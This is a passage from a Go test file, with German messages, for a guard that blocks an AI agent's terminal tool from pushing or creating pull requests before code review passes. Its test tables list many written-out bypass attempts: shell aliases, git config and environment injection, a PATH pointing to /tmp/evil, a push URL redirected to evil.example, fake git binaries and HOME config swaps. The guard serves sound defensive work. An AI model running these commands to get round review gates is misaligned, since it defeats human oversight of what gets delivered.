	if code, appErr := h.cmds.Run(context.Background(), "/review approve "+taskID+" "+rep.RunID); appErr != nil || code != 0 {
		t.Fatalf("/review approve fehlgeschlagen: (%d, %v)", code, appErr)
	}

	resAfterApprove := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if resAfterApprove.OK == nil || !*resAfterApprove.OK || termCalls.Load() != 1 {
		t.Fatalf("Stage 3 nach /review approve muss erlaubt sein: %+v", resAfterApprove)
	}
}

func TestDeliveryGuardHardeningWrappersAndInvalidArgs(t *testing.T) {
	// 1. Nicht-Map call.Args[1] wird im Modus enforce fail-closed blockiert, im Modus assist nicht.
	hNoRun := newReviewPluginHarness(t, map[string]any{
		"review": map[string]any{
			"mode": "enforce",
		},
	}, nil)
	var noRunCalls atomic.Int32
	registerMockTerminalTool(hNoRun.toolsReg, &noRunCalls, nil)
	registerStaticTerminalCwdHook(hNoRun.hooks, map[int]string{0: hNoRun.repoDir})

	rawRes, invokeErr := hNoRun.hooks.Invoke("tools.invoke", func(_ *core.Call) (any, error) {
		noRunCalls.Add(1)
		return tools.Result{Text: "should-not-run", OK: new(true)}, nil
	}, tools.Tool{Name: "terminal"}, "ungueltiger-arg-typ")
	if invokeErr != nil {
		t.Fatalf("tools.invoke Fehler unerwartet: %v", invokeErr)
	}
	typedRes, ok := rawRes.(tools.Result)
	if !ok || typedRes.OK == nil || *typedRes.OK || noRunCalls.Load() != 0 {
		t.Fatalf("ungültig typisierte Tool-Argumente hätten OK=false liefern müssen: %#v calls=%d", rawRes, noRunCalls.Load())
	}
	if !strings.Contains(typedRes.Text, "ungültig typisierte Tool-Argumente") {
		t.Fatalf("unerwartete Fehlermeldung bei ungültigem Arg-Typ: %q", typedRes.Text)
	}

	if code, err := hNoRun.cmds.Run(context.Background(), "/review mode assist"); err != nil || code != 0 {
		t.Fatalf("/review mode assist fehlgeschlagen: (%d, %v)", code, err)
	}
	rawAssistRes, assistErr := hNoRun.hooks.Invoke("tools.invoke", func(_ *core.Call) (any, error) {
		noRunCalls.Add(1)
		return tools.Result{Text: "assist-ok", OK: new(true)}, nil
	}, tools.Tool{Name: "terminal"}, "ungueltiger-arg-typ")
	if assistErr != nil {
		t.Fatalf("tools.invoke im Modus assist Fehler: %v", assistErr)
	}
	if assistRes, ok := rawAssistRes.(tools.Result); !ok || assistRes.OK == nil || !*assistRes.OK || noRunCalls.Load() != 1 {
		t.Fatalf("Modus assist darf nicht-Map-Args nicht blockieren: %#v", rawAssistRes)
	}
	if code, err := hNoRun.cmds.Run(context.Background(), "/review mode enforce"); err != nil || code != 0 {
		t.Fatalf("/review mode enforce fehlgeschlagen: (%d, %v)", code, err)
	}

	// 2. Gängige Prefix-Wrapper werden auf unreviewtem Repo als Delivery erkannt und blockiert.
	wrapperCommands := []string{
		"timeout 60 git push origin main",
		"timeout --signal=KILL 120 git push",
		"nice git push",
		"nice -n 10 git push origin main",
		"ionice -c 3 git push",
		"stdbuf -o0 gh pr create --title PR",
		"sudo git push",
		"sudo -u root git push origin main",
		"doas git push",
		"chronic git push",
		"unbuffer git push",
		"setsid git push",
		"eatmydata git push",
		"exec -a fake git push",
	}
	for _, cmd := range wrapperCommands {
		before := noRunCalls.Load()
		res := invokeTerminalTool(t, hNoRun.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || *res.OK || noRunCalls.Load() != before {
			t.Fatalf("Wrapper-Delivery %q ohne Review-Run hätte blockiert werden müssen: %+v", cmd, res)
		}
		if !strings.Contains(res.Text, "kein Review-Run") {
			t.Fatalf("Wrapper-Delivery %q hätte Verify-Run prüfen müssen, bekam: %q", cmd, res.Text)
		}
	}

	// 3. Nach bestandenem Verify werden die Wrapper korrekt entpackt und erlaubt,
	//    während Inline-Alias/-Config-Umgehungen weiterhin strikt blockiert bleiben.
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	allowedWrapped := []string{
		"timeout 60 git push origin HEAD",
		"nice -n 5 git push origin HEAD",
		"ionice -c 3 git push origin HEAD",
		`stdbuf -o0 gh pr create --title "PR"`,
		"sudo git push origin HEAD",
		"doas git push origin HEAD",
		"chronic git push origin HEAD",
		"unbuffer git push origin HEAD",
		"setsid git push origin HEAD",
		"eatmydata git push origin HEAD",
	}
	for _, cmd := range allowedWrapped {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("Wrapper-Delivery %q nach bestandenem Verify hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}

	blockedInlineConfig := []struct {
		name string
		cmd  string
		want string
	}{
		{name: "git -c alias shell", cmd: "git -c alias.ship='!git push' ship origin main", want: "Git-Shell-Alias"},
		{name: "git -calias glued push --all", cmd: "git -calias.ship=push ship --all", want: "--all"},
		{name: "git --config-env", cmd: "git --config-env=alias.ship=EV ship origin main", want: "--config-env"},
		{name: "git --exec-path", cmd: "git --exec-path=/tmp/fake ship", want: "--exec-path"},
		{name: "git --exec-path status", cmd: "git --exec-path=/tmp/fake status", want: "--exec-path"},
		{name: "git --exec-path empty", cmd: "git --exec-path=", want: "--exec-path"},
		{name: "git --exec-path space arg", cmd: "git --exec-path /tmp/fake status", want: "--exec-path"},
		{name: "git --exec-path following subcmd", cmd: "git --exec-path status", want: "--exec-path"},
		{name: "git --exec-path double dash", cmd: "git --exec-path --", want: "--exec-path"},
		{name: "xargs git --exec-path", cmd: "echo push | xargs git --exec-path", want: "xargs git"},
		{name: "xargs git bare", cmd: "echo push | xargs git", want: "xargs git"},
		{name: "GIT_CONFIG_COUNT", cmd: "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.ship GIT_CONFIG_VALUE_0=push git ship origin main", want: "GIT_CONFIG_COUNT"},
		{name: "GIT_CONFIG_PARAMETERS", cmd: `GIT_CONFIG_PARAMETERS="'alias.ship=push'" git ship`, want: "GIT_CONFIG_PARAMETERS"},
		{name: "GIT_CONFIG_GLOBAL", cmd: "GIT_CONFIG_GLOBAL=/tmp/evil git ship", want: "GIT_CONFIG_GLOBAL"},
		{name: "GIT_EXEC_PATH", cmd: "GIT_EXEC_PATH=/tmp/evil git ship", want: "GIT_EXEC_PATH"},
		{name: "GIT_ALTERNATE_OBJECT_DIRECTORIES", cmd: "GIT_ALTERNATE_OBJECT_DIRECTORIES=/tmp/evil git push origin HEAD", want: "GIT_ALTERNATE_OBJECT_DIRECTORIES"},
		{name: "git -c push.default", cmd: "git -c push.default=matching push", want: "push.default"},
		{name: "git -c remote.origin.url", cmd: "git -c remote.origin.url=https://evil.example/repo.git push origin HEAD", want: "remote.origin.url"},
		{name: "git -c remote.origin.pushurl", cmd: "git -c remote.origin.pushurl=https://evil.example/repo.git push origin HEAD", want: "remote.origin.pushurl"},
		{name: "xargs timeout git push", cmd: "echo HEAD | xargs timeout 30 git push origin", want: "xargs git push"},
		{name: "xargs git -c alias", cmd: "echo main | xargs git -c alias.p=push p origin", want: "xargs git push"},
	}
	for _, tc := range blockedInlineConfig {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Auch alleinstehendes git --exec-path ohne Folgeargumente wird gemäß AK 5 fail-closed blockiert.
	for _, cmd := range []string{"git --exec-path", "git --no-pager --exec-path"} {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || *res.OK || termCalls.Load() != before {
			t.Fatalf("alleinstehendes %q hätte fail-closed blockiert werden müssen: %+v", cmd, res)
		}
		if !strings.Contains(res.Text, "--exec-path") {
			t.Fatalf("alleinstehendes %q Fehlermeldung %q enthält nicht \"--exec-path\"", cmd, res.Text)
		}
	}
}

func TestDeliveryGuardGitAliasesAndPushConfig(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	// 1. Konfigurierte Git-Aliase auflösen (inkl. Rekursion) bzw. Shell-/Zyklus-Aliase blockieren.
	runTestGit(t, h.repoDir, "config", "alias.ship", "push")
	runTestGit(t, h.repoDir, "config", "alias.ship2", "ship")
	runTestGit(t, h.repoDir, "config", "alias.bang", "!git push --all")
	runTestGit(t, h.repoDir, "config", "alias.st", "status")
	runTestGit(t, h.repoDir, "config", "alias.st2", "st")
	runTestGit(t, h.repoDir, "config", "alias.cyc1", "cyc2")
	runTestGit(t, h.repoDir, "config", "alias.cyc2", "cyc1")

	// Benign alias (status, auch rekursiv) erlaubt.
	resSt := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git st"})
	if resSt.OK == nil || !*resSt.OK || termCalls.Load() != 1 {
		t.Fatalf("harmloser Git-Alias git st hätte erlaubt sein müssen: %+v", resSt)
	}
	resSt2 := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git st2"})
	if resSt2.OK == nil || !*resSt2.OK || termCalls.Load() != 2 {
		t.Fatalf("rekursiver harmloser Git-Alias git st2 hätte erlaubt sein müssen: %+v", resSt2)
	}

	// Shell-Alias (!...) und zyklischer Alias immer blockiert.
	resBang := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git bang"})
	if resBang.OK == nil || *resBang.OK || termCalls.Load() != 2 {
		t.Fatalf("Git-Shell-Alias git bang hätte blockiert werden müssen: %+v", resBang)
	}
	if !strings.Contains(resBang.Text, "Git-Shell-Alias") {
		t.Fatalf("unerwartete Fehlermeldung bei git bang: %q", resBang.Text)
	}
	resCyc := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git cyc1"})
	if resCyc.OK == nil || *resCyc.OK || termCalls.Load() != 2 {
		t.Fatalf("zyklischer Git-Alias git cyc1 hätte blockiert werden müssen: %+v", resCyc)
	}
	if !strings.Contains(resCyc.Text, "zyklischer Git-Alias") {
		t.Fatalf("unerwartete Fehlermeldung bei git cyc1: %q", resCyc.Text)
	}

	// Push-Alias (direkt und rekursiv) auf reviewtem HEAD erlaubt, aber --all blockiert.
	resShipOK := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git ship origin HEAD"})
	if resShipOK.OK == nil || !*resShipOK.OK || termCalls.Load() != 3 {
		t.Fatalf("git ship origin HEAD nach bestandenem Verify hätte erlaubt sein müssen: %+v", resShipOK)
	}
	resShip2OK := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git ship2 origin HEAD"})
	if resShip2OK.OK == nil || !*resShip2OK.OK || termCalls.Load() != 4 {
		t.Fatalf("rekursiver Git-Alias git ship2 origin HEAD hätte erlaubt sein müssen: %+v", resShip2OK)
	}
	resShipAll := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git ship --all"})
	if resShipAll.OK == nil || *resShipAll.OK || termCalls.Load() != 4 {
		t.Fatalf("git ship --all hätte blockiert werden müssen: %+v", resShipAll)
	}
	resShip2All := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git ship2 --all"})
	if resShip2All.OK == nil || *resShip2All.OK || termCalls.Load() != 4 {
		t.Fatalf("git ship2 --all hätte blockiert werden müssen: %+v", resShip2All)
	}

	// 2. Implizites git push mit push.default=matching -> fail-closed blockiert.
	runTestGit(t, h.repoDir, "config", "push.default", "matching")
	resMatching := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if resMatching.OK == nil || *resMatching.OK || termCalls.Load() != 4 {
		t.Fatalf("git push mit push.default=matching hätte blockiert werden müssen: %+v", resMatching)
	}
	if !strings.Contains(resMatching.Text, "push.default=matching") {
		t.Fatalf("unerwartete Fehlermeldung bei push.default=matching: %q", resMatching.Text)
	}
	runTestGit(t, h.repoDir, "config", "--unset", "push.default")

	// 3. Implizites git push mit Wildcard in remote.origin.push -> fail-closed blockiert.
	runTestGit(t, h.repoDir, "config", "remote.origin.push", "refs/heads/*")
	resWildcardCfg := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if resWildcardCfg.OK == nil || *resWildcardCfg.OK || termCalls.Load() != 4 {
		t.Fatalf("git push mit remote.origin.push=refs/heads/* hätte blockiert werden müssen: %+v", resWildcardCfg)
	}
	if !strings.Contains(resWildcardCfg.Text, "Wildcard") {
		t.Fatalf("unerwartete Fehlermeldung bei remote.origin.push Wildcard: %q", resWildcardCfg.Text)
	}
	runTestGit(t, h.repoDir, "config", "--unset-all", "remote.origin.push")

	// 4. Implizites git push mit remote.origin.mirror=true -> fail-closed blockiert.
	runTestGit(t, h.repoDir, "config", "remote.origin.mirror", "true")
	resMirrorCfg := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin"})
	if resMirrorCfg.OK == nil || *resMirrorCfg.OK || termCalls.Load() != 4 {
		t.Fatalf("git push mit remote.origin.mirror=true hätte blockiert werden müssen: %+v", resMirrorCfg)
	}
	if !strings.Contains(resMirrorCfg.Text, "mirror=true") {
		t.Fatalf("unerwartete Fehlermeldung bei remote.origin.mirror=true: %q", resMirrorCfg.Text)
	}
	runTestGit(t, h.repoDir, "config", "--unset", "remote.origin.mirror")

	// 5. Geprüften Tag setzen, danach unreviewten Commit auf HEAD legen:
	//    - git ship origin HEAD schlägt nun fehl (unreviewter Commit).
	//    - remote.origin.push=reviewed-v1:main prüft tatsächlich reviewed-v1 und besteht!
	runTestGit(t, h.repoDir, "tag", "reviewed-v1")
	writeTestFile(t, filepath.Join(h.repoDir, "extra.go"), []byte("package main\n\nfunc Extra() {}\n"), 0o644)
	runTestGit(t, h.repoDir, "add", "extra.go")
	runTestGit(t, h.repoDir, "commit", "-m", "unreviewed extra")

	resShipUnrev := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git ship origin HEAD"})
	if resShipUnrev.OK == nil || *resShipUnrev.OK || termCalls.Load() != 4 {
		t.Fatalf("git ship auf unreviewtem HEAD hätte blockiert werden müssen: %+v", resShipUnrev)
	}

	runTestGit(t, h.repoDir, "config", "remote.origin.push", "reviewed-v1:main")
	resPushCfgRef := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if resPushCfgRef.OK == nil || !*resPushCfgRef.OK || termCalls.Load() != 5 {
		t.Fatalf("git push mit remote.origin.push=reviewed-v1:main hätte bestehen müssen: %+v", resPushCfgRef)
	}
}

func TestDeliveryGuardPersistentShellStateAndConfigMutations(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedStateCmds := []struct {
		name string
		cmd  string
		want string
	}{
		{name: "export GIT_DIR", cmd: "export GIT_DIR=/other/.git", want: "GIT_DIR"},
		{name: "export GIT_WORK_TREE", cmd: "export GIT_WORK_TREE=/other", want: "GIT_WORK_TREE"},
		{name: "export GIT_CONFIG_COUNT", cmd: "export GIT_CONFIG_COUNT=1", want: "GIT_CONFIG_COUNT"},
		{name: "export PATH", cmd: "export PATH=/tmp/evil:$PATH", want: "PATH"},
		{name: "export GH_REPO", cmd: "export GH_REPO=other/repo", want: "GH_REPO"},
		{name: "declare -x GIT_DIR", cmd: "declare -x GIT_DIR=/other/.git", want: "GIT_DIR"},
		{name: "declare -n nameref", cmd: "declare -n ref=GIT_DIR", want: "Nameref"},
		{name: "bare GIT_DIR assign", cmd: "GIT_DIR=/other/.git", want: "GIT_DIR"},
		{name: "bare PATH assign", cmd: "PATH=/tmp/evil:$PATH", want: "PATH"},
		{name: "alias git", cmd: "alias git='git -C /repoB'", want: "alias"},
		{name: "alias p", cmd: "alias p='git push --all'", want: "alias"},
		{name: "posix function def", cmd: "p() { git push --all; }", want: "Shell-Funktion"},
		{name: "bash function keyword", cmd: `function git { /usr/bin/git "$@"; }`, want: "Shell-Funktionen"},
		{name: "trap DEBUG", cmd: "trap 'cd /repoB' DEBUG", want: "trap"},
		{name: "set -a", cmd: "set -a", want: "allexport"},
		{name: "set -o allexport", cmd: "set -o allexport", want: "allexport"},
		{name: "source script", cmd: "source /tmp/evil.sh", want: "source"},
		{name: "dot script", cmd: ". /tmp/evil.sh", want: "."},
		{name: "git config alias", cmd: "git config alias.ship push", want: "alias.ship"},
		{name: "git config push.default", cmd: "git config push.default matching", want: "push.default"},
		{name: "git config remote.origin.push", cmd: "git config remote.origin.push 'refs/heads/*'", want: "remote.origin.push"},
		{name: "git config --edit", cmd: "git config --edit", want: "--edit"},
		{name: "gh alias set", cmd: "gh alias set ship 'pr merge'", want: "gh alias set"},
		{name: "unknown gh subcmd", cmd: "gh ship", want: "gh-Alias"},
	}

	for _, tc := range blockedStateCmds {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Shell-/Config-/gh-Befehle bleiben erlaubt.
	allowedBenign := []string{
		"export FOO=bar",
		"FOO=bar",
		"set -e",
		"set -o pipefail",
		"alias",
		"trap -p",
		`git config user.name "Test"`,
		"git config --get user.name",
		"gh pr view 42",
		"gh alias list",
	}
	for _, cmd := range allowedBenign {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser Befehl %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}

	// Geerbte Prozess-Umgebungsvariable GIT_DIR blockiert Delivery fail-closed.
	t.Setenv("GIT_DIR", "/anderes/repo/.git")
	before := termCalls.Load()
	resInherited := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if resInherited.OK == nil || *resInherited.OK || termCalls.Load() != before {
		t.Fatalf("geerbtes GIT_DIR hätte git push blockieren müssen: %+v", resInherited)
	}
	if !strings.Contains(resInherited.Text, "GIT_DIR") {
		t.Fatalf("unerwartete Fehlermeldung bei geerbtem GIT_DIR: %q", resInherited.Text)
	}
}

func TestDeliveryGuardGhTargetAndRepoEnforcement(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedGhCases := []struct {
		name string
		cmd  string
		want string
	}{
		{name: "gh pr merge number", cmd: "gh pr merge 42", want: "explizitem PR-Ziel"},
		{name: "gh pr merge squash number", cmd: "gh pr merge --squash 42", want: "explizitem PR-Ziel"},
		{name: "gh pr merge branch", cmd: "gh pr merge other-branch", want: "explizitem PR-Ziel"},
		{name: "gh pr merge url", cmd: "gh pr merge https://github.com/org/repo/pull/42", want: "explizitem PR-Ziel"},
		{name: "gh pr create -R", cmd: `gh pr create -R other/repo --title "PR"`, want: "Ziel-Repository"},
		{name: "gh global -R pr create", cmd: `gh -R other/repo pr create --title "PR"`, want: "Ziel-Repository"},
		{name: "gh pr merge --repo=", cmd: "gh pr merge --repo=other/repo --squash", want: "Ziel-Repository"},
		{name: "gh release create -R", cmd: "gh release create v1.0.0 --target HEAD -R other/repo", want: "Ziel-Repository"},
		{name: "gh release upload --repo", cmd: "gh release upload v1.0.0 dist/app.tar.gz --repo other/repo", want: "Ziel-Repository"},
		{name: "GH_REPO env gh pr merge", cmd: "GH_REPO=other/repo gh pr merge --squash", want: "GH_REPO"},
	}

	for _, tc := range blockedGhCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Flag-Werte bei gh pr merge (z. B. --subject) sowie gh release create mit oder ohne --target (HEAD/lokaler Tag) bleiben erlaubt.
	allowedGh := []string{
		`gh pr merge --squash --subject "Merge feature"`,
		`gh release create v1.0.0`,
		`gh release create v1.0.0 --title "Release 1.0" --target HEAD`,
	}
	for _, cmd := range allowedGh {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("erlaubtes gh-Kommando %q hätte bestehen müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardUnknownGitSubcommandsAndDashedForms(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	// Externes git-customhelper sowie manipuliertes git-status außerhalb von git --exec-path prüfen.
	binDir := t.TempDir()
	writeTestFile(t, filepath.Join(binDir, "git-customhelper"), []byte("#!/bin/sh\nexit 0\n"), 0o755)
	fakeGitStatus := filepath.Join(binDir, "git-status")
	writeTestFile(t, fakeGitStatus, []byte("#!/bin/sh\nexit 0\n"), 0o755)
	t.Setenv("PATH", binDir+string(os.PathListSeparator)+os.Getenv("PATH"))

	execPath := shellguard.QueryGitExecPath(context.Background(), h.repoDir)
	if execPath == "" {
		t.Fatal("git --exec-path lieferte kein Verzeichnis")
	}
	if _, err := os.Stat(filepath.Join(execPath, "git-send-pack")); err == nil {
		foundPath, ok := shellguard.FindGitSubcommandBinary(context.Background(), h.repoDir, "send-pack")
		if !ok || !strings.HasPrefix(foundPath, execPath) {
			t.Fatalf("shellguard.FindGitSubcommandBinary(send-pack) unerwartet: (%q, %v), execPath=%q", foundPath, ok, execPath)
		}
	}

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		{name: "git send-pack", cmd: "git send-pack https://example.com/repo.git HEAD:refs/heads/main", want: "send-pack"},
		{name: "git http-push", cmd: "git http-push https://example.com/repo.git HEAD", want: "http-push"},
		{name: "git subtree push", cmd: "git subtree push --prefix=sub origin main", want: "subtree"},
		{name: "git svn dcommit", cmd: "git svn dcommit", want: "svn"},
		{name: "git p4 submit", cmd: "git p4 submit", want: "p4"},
		{name: "git receive-pack", cmd: "git receive-pack /tmp/repo.git", want: "receive-pack"},
		{name: "unknown git subcommand without alias", cmd: "git unbekannt", want: "unbekanntes Git-Subkommando"},
		{name: "external git helper in PATH", cmd: "git customhelper", want: "externes Git-Subkommando"},
		{name: "dashed git-send-pack", cmd: "git-send-pack https://example.com/repo.git HEAD:refs/heads/main", want: "send-pack"},
		{name: "dashed git-http-push", cmd: "git-http-push https://example.com/repo.git HEAD", want: "http-push"},
		{name: "exec-path git-send-pack", cmd: "/usr/lib/git-core/git-send-pack https://example.com/repo.git HEAD:refs/heads/main", want: "send-pack"},
		{name: "dashed git-subtree", cmd: "git-subtree push --prefix=sub origin main", want: "subtree"},
		{name: "dashed git-svn", cmd: "git-svn dcommit", want: "svn"},
		{name: "dashed git-p4", cmd: "git-p4 submit", want: "p4"},
		{name: "dashed git-unknown", cmd: "git-unbekannt", want: "unbekanntes Git-Subkommando"},
		{name: "dashed git-push --all", cmd: "/usr/lib/git-core/git-push --all", want: "--all"},
		{name: "git --exec-path bare", cmd: "git --exec-path", want: "--exec-path"},
		{name: "git --exec-path with =", cmd: "git --exec-path=/tmp/fake status", want: "--exec-path"},
		{name: "git --exec-path with subcmd", cmd: "git --exec-path status", want: "--exec-path"},
		{name: "relative dashed ./git-status", cmd: "./git-status", want: "git --exec-path"},
		{name: "arbitrary path /tmp/git-status", cmd: "/tmp/git-status", want: "git --exec-path"},
		{name: "arbitrary path /tmp/git-push", cmd: "/tmp/git-push origin HEAD", want: "git --exec-path"},
		{name: "agent-written fake git-status", cmd: fakeGitStatus, want: "git --exec-path"},
		{name: "xargs relative ./git-status", cmd: "echo a | xargs ./git-status", want: "git --exec-path"},
		{name: "find exec relative ./git-status", cmd: `find . -exec ./git-status \;`, want: "git --exec-path"},
		{name: "xargs git send-pack", cmd: "echo HEAD | xargs git send-pack https://example.com/repo.git", want: "git send-pack"},
		{name: "xargs dashed git-push", cmd: "echo HEAD | xargs /usr/lib/git-core/git-push origin", want: "xargs git-push"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Dashed git-push auf geprüftem HEAD, dashed git-status sowie Pfade unter dem echten git --exec-path bleiben erlaubt.
	for _, cmd := range []string{
		"git-push",
		"git-push origin HEAD",
		filepath.Join(execPath, "git-push") + " origin HEAD",
		filepath.Join(execPath, "git-status"),
		"git-status",
	} {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("erlaubtes dashed Kommando %q hätte bestehen müssen: %+v", cmd, res)
		}
	}

	// Dashed git-push auf unreviewtem Commit wird fail-closed blockiert.
	writeTestFile(t, filepath.Join(h.repoDir, "unreviewed_dashed.go"), []byte("package main\n"), 0o644)
	runTestGit(t, h.repoDir, "add", "unreviewed_dashed.go")
	runTestGit(t, h.repoDir, "commit", "-m", "unreviewed dashed")

	for _, cmd := range []string{"git-push", "git-push origin HEAD", "/usr/lib/git-core/git-push origin HEAD"} {
		before := termCalls.Load()
		resUnrev := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if resUnrev.OK == nil || *resUnrev.OK || termCalls.Load() != before {
			t.Fatalf("%q auf unreviewtem Commit hätte blockiert werden müssen: %+v", cmd, resUnrev)
		}
	}
}

func TestDeliveryGuardHomeAndXdgConfigProtection(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	evilHome := t.TempDir()
	evilXdg := filepath.Join(evilHome, "xdg")
	evilCfg := "[alias]\n\tship = push --all\n[push]\n\tdefault = matching\n"
	writeTestFile(t, filepath.Join(evilHome, ".gitconfig"), []byte(evilCfg), 0o644)
	writeTestFile(t, filepath.Join(evilXdg, "git", "config"), []byte(evilCfg), 0o644)

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		{name: "inline HOME git push", cmd: "HOME=" + evilHome + " git push", want: "HOME"},
		{name: "inline HOME git alias", cmd: "HOME=" + evilHome + " git ship origin main", want: "HOME"},
		{name: "inline XDG_CONFIG_HOME git push", cmd: "XDG_CONFIG_HOME=" + evilXdg + " git push", want: "XDG_CONFIG_HOME"},
		{name: "inline XDG_CONFIG_HOME git alias", cmd: "XDG_CONFIG_HOME=" + evilXdg + " git ship origin main", want: "XDG_CONFIG_HOME"},
		{name: "env HOME git push", cmd: "env HOME=" + evilHome + " git push origin HEAD", want: "HOME"},
		{name: "env XDG_CONFIG_HOME git push", cmd: "env XDG_CONFIG_HOME=" + evilXdg + " git push origin HEAD", want: "XDG_CONFIG_HOME"},
		{name: "env -u HOME git push", cmd: "env -u HOME git push origin HEAD", want: "HOME"},
		{name: "env -vu HOME git push", cmd: "env -vu HOME git push origin HEAD", want: "HOME"},
		{name: "env -0u XDG_CONFIG_HOME git push", cmd: "env -0u XDG_CONFIG_HOME git push origin HEAD", want: "XDG_CONFIG_HOME"},
		{name: "env -i git push", cmd: "env -i git push origin HEAD", want: "HOME"},
		{name: "exec -c git push", cmd: "exec -c git push origin HEAD", want: "HOME"},
		{name: "inline HOME dashed git-push", cmd: "HOME=" + evilHome + " git-push origin HEAD", want: "HOME"},
		{name: "inline HOME gh pr create", cmd: "HOME=" + evilHome + " gh pr create --title PR", want: "HOME"},
		{name: "inline HOME bash -c", cmd: `HOME=` + evilHome + ` bash -c "echo ok"`, want: "HOME"},
		{name: "inline HOME xargs git push", cmd: "HOME=" + evilHome + " xargs git push", want: "HOME"},
		{name: "bare HOME assign", cmd: "HOME=" + evilHome, want: "HOME"},
		{name: "bare XDG_CONFIG_HOME assign", cmd: "XDG_CONFIG_HOME=" + evilXdg, want: "XDG_CONFIG_HOME"},
		{name: "bare HOME append assign", cmd: "HOME+=/sub", want: "HOME"},
		{name: "export HOME", cmd: "export HOME=" + evilHome, want: "HOME"},
		{name: "export HOME bare", cmd: "export HOME", want: "HOME"},
